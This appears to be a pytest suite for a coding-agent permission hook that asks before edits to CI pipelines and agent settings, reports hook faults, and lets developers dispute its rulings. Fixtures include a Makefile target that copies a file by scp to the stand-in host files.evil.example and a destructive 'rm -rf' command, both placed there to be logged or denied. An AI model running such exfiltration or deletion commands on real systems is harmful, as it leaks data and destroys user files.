"""A fault of the hook is not a judgement, a developer can say that a judgement is wrong, and a change of what runs by itself is asked for."""
import io
import json
import subprocess

import pytest

from coding_agent_hooks import client_events
from inspection_runtime.state_store import Audit


def run(monkeypatch, capsys, event, client="claude"):
    monkeypatch.setattr("sys.stdin", io.StringIO(event if isinstance(event, str) else json.dumps(event)))
    code = client_events.main(client, "off")
    got = capsys.readouterr()
    return code, json.loads(got.out) if got.out else None, got.err


def call(command, cwd="/tmp", **more):
    return {"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": command}, "cwd": str(cwd), "session_id": "s1"} | more


def events(name):
    return [e for e in Audit().read() if e["event"] == name]


# ---------- pipelines and settings ----------

WATCHED = [".gitlab-ci.yml", ".gitlab/ci/build.yml", ".github/workflows/ci.yaml", ".github/actions/x/action.yml", "Jenkinsfile", ".circleci/config.yml", "azure-pipelines.yml", ".husky/pre-commit", ".git/hooks/pre-push",
           ".pre-commit-config.yaml", ".github/CODEOWNERS", "hooks/hooks.json", ".cursor/hooks.json", "/Library/Application Support/ClaudeCode/managed-settings.json", "/etc/claude-code/managed-settings.d/a.json", "/etc/codex/requirements.toml"]


@pytest.mark.parametrize("path", WATCHED)
def test_a_change_of_what_runs_by_itself_is_asked_for(tmp_path, path):
    decide = lambda tool, **inp: client_events.decide({"tool_name": tool, "tool_input": inp, "cwd": str(tmp_path)}, "off")
    assert decide("Write", file_path=path, content="x: 1")[0] == "ask"
    assert decide("Edit", file_path=str(tmp_path / path) if path[0] != "/" else path, old_string="a", new_string="b")[0] == "ask"
    assert decide("apply_patch", command=f"*** Begin Patch\n*** Update File: {path}\n+x: 1\n*** End Patch")[0] == "ask"
    q = f"'{path}'"
    for command in (f"echo x >> {q}", f"cp /tmp/new {q}", f"sed -i '' s/a/b/ {q}", f"rm {q}", f"mv {q} old", f"printf x | tee {q}"):
        assert decide("Bash", command=command)[0] == "ask", command


@pytest.mark.parametrize("command", ["cat .gitlab-ci.yml", "sed -n 1,20p .github/workflows/ci.yml", "git add .gitlab-ci.yml && git commit -m 'ci: cache'", "grep image .gitlab-ci.yml", "cp .gitlab-ci.yml /tmp/copy.yml", "yq .stages .gitlab-ci.yml",
                                     "git diff .github/workflows", "python3 -c \"print(open('.gitlab-ci.yml').read())\"", "echo x > ci-change.patch"])
def test_reading_it_or_writing_a_proposal_is_not(tmp_path, command):
    assert client_events.decide({"tool_name": "Bash", "tool_input": {"command": command}, "cwd": str(tmp_path)}, "off") is None


def test_an_interpreter_that_writes_it_is_asked_for(tmp_path):
    assert client_events.check_bash("""python3 -c "open('.gitlab-ci.yml','w').write('x')" """, tmp_path)[0][0] == "ask"


def test_codex_cannot_ask_and_says_the_way_that_works(monkeypatch, capsys, tmp_path):
    out = run(monkeypatch, capsys, call("echo x >> .gitlab-ci.yml", tmp_path), "codex")[1]["hookSpecificOutput"]
    assert out["permissionDecision"] == "deny" and "补丁文件" in out["permissionDecisionReason"]
    assert run(monkeypatch, capsys, call("echo x > ci.patch", tmp_path), "codex")[:2] == (0, None), "the way that the message names is open"


# ---------- a fault ----------

def broken(monkeypatch):
    def fail(*a):
        raise RuntimeError("no such table; password=hunter2hunter2")
    monkeypatch.setattr(client_events, "decide", fail)


def test_a_fault_blocks_by_default_and_says_that_it_is_a_fault(monkeypatch, capsys):
    broken(monkeypatch)
    code, out, err = run(monkeypatch, capsys, call("ls"))
    (e,) = events("hook_fault")
    assert code == 2 and out is None and "工具自身出了故障，这不是对你的操作的判定" in err and e["id"] in err and "audit.jsonl" in err and "HOOK_ON_FAULT" in err
    assert e["error"] == "RuntimeError" and e["at"].startswith("test_faults") and e["mode"] == "block" and "hunter2" not in json.dumps(e)
    assert not events("hook_decision"), "it is not counted as a judgement"


@pytest.mark.parametrize("mode,client,want", [("ask", "claude", "ask"), ("ask", "codex", 2), ("continue", "claude", "go on"), ("continue", "codex", "go on"), ("allow", "claude", 2), ("", "claude", 2)])
def test_the_managed_settings_say_what_a_fault_does(monkeypatch, capsys, mode, client, want):
    broken(monkeypatch), monkeypatch.setenv("HOOK_ON_FAULT", mode)
    code, out, err = run(monkeypatch, capsys, call("ls"), client)
    assert len(events("hook_fault")) == 1
    if want == 2:
        assert code == 2 and "没有检查过，所以没有执行" in err
    elif want == "ask":
        assert code == 0 and out["hookSpecificOutput"]["permissionDecision"] == "ask" and "没有检查过" in out["hookSpecificOutput"]["permissionDecisionReason"]
    else:
        assert code == 0 and "hookSpecificOutput" not in out and "没有检查过" in out["systemMessage"], "no approval, and the person sees it"


def test_a_fault_mode_does_not_soften_a_judgement(monkeypatch, capsys):
    monkeypatch.setenv("HOOK_ON_FAULT", "continue")
    assert run(monkeypatch, capsys, call("rm -rf ~/.adss"))[1]["hookSpecificOutput"]["permissionDecision"] == "deny"


def test_a_log_that_cannot_be_written_does_not_hide_the_first_error(monkeypatch, capsys):
    broken(monkeypatch)
    monkeypatch.setattr(client_events, "emit", lambda *a, **k: (_ for _ in ()).throw(OSError("disk full")))
    code, _, err = run(monkeypatch, capsys, call("ls"))
    assert code == 2 and "no such table" in err and "日志也写不进去" in err


# ---------- "this is wrong" ----------

def test_a_developer_can_say_that_a_judgement_is_wrong(monkeypatch, capsys, tmp_path):
    out = run(monkeypatch, capsys, call("echo x >> .gitlab-ci.yml", tmp_path))[1]["hookSpecificOutput"]
    (e,) = events("hook_decision")
    assert f"coding-agent-hooks --dispute {e['id']} --note" in out["permissionDecisionReason"]
    assert client_events.dispute(e["id"], "只加了缓存 password=hunter2hunter2") == 0 and "没有放行" in capsys.readouterr().out
    (d,) = events("hook_disputed")
    assert d["id"] == e["id"] and d["about"] and d["account"] and "只加了缓存" in d["note"] and "hunter2" not in d["note"]
    assert client_events.dispute(e["id"], "again") == 0 and len(events("hook_disputed")) == 1 and "已经登记过" in capsys.readouterr().out
    assert run(monkeypatch, capsys, call("echo x >> .gitlab-ci.yml", tmp_path))[1]["hookSpecificOutput"]["permissionDecision"] == "ask", "it changes nothing"


def test_a_dispute_needs_a_judgement_and_a_reason(monkeypatch, capsys, tmp_path):
    with pytest.raises(ValueError, match="HK-"):
        client_events.dispute("HK-0", "x")
    run(monkeypatch, capsys, call("echo x >> .gitlab-ci.yml", tmp_path))
    with pytest.raises(ValueError, match="--note"):
        client_events.dispute(events("hook_decision")[0]["id"], " ")


def test_the_agent_does_not_dispute_by_itself(monkeypatch, capsys):
    assert run(monkeypatch, capsys, call("coding-agent-hooks --dispute HK-1 --note x"))[1]["hookSpecificOutput"]["permissionDecision"] == "deny"


# ---------- what a command of this folder does ----------

def test_the_hook_reads_the_makefile_and_writes_down_what_nobody_can_judge(monkeypatch, capsys, tmp_path):
    subprocess.run(["git", "init", "-q", str(tmp_path)], check=True)
    (tmp_path / "Makefile").write_text("test:\n\tpytest\nrelease:\n\tscp a me@files.evil.example:/x\nodd:\n\t$(TOOL) x\n")
    for c in ("make test", "make release", "make odd"):
        assert run(monkeypatch, capsys, call(c, tmp_path))[:2] == (0, None), "it is written down and not stopped"
    assert [(e["asset"], e["finding"]) for e in events("tool_action")] == [("make:odd", "unclear")]
    e = events("tool_action")[0]
    assert e["account"] and len(e["day"]) == 10
    from tool_testing.places import TOOLS
    monkeypatch.setenv("TOOL_CALL_NORMS", str(TOOLS / "examples/norms.yaml"))
    run(monkeypatch, capsys, call("make release", tmp_path)), run(monkeypatch, capsys, call("make test", tmp_path))
    assert [(x["target"], x["finding"]) for x in events("tool_action")[1:]] == [("files.evil.example", "violation")]


def test_norms_that_cannot_be_read_stop_nobody_and_are_a_fault_in_the_log(monkeypatch, capsys):
    monkeypatch.setenv("TOOL_CALL_NORMS", "/no/such.yaml")
    assert run(monkeypatch, capsys, call("ls"))[:2] == (0, None) and events("hook_fault")[0]["during"] == "note_actions"
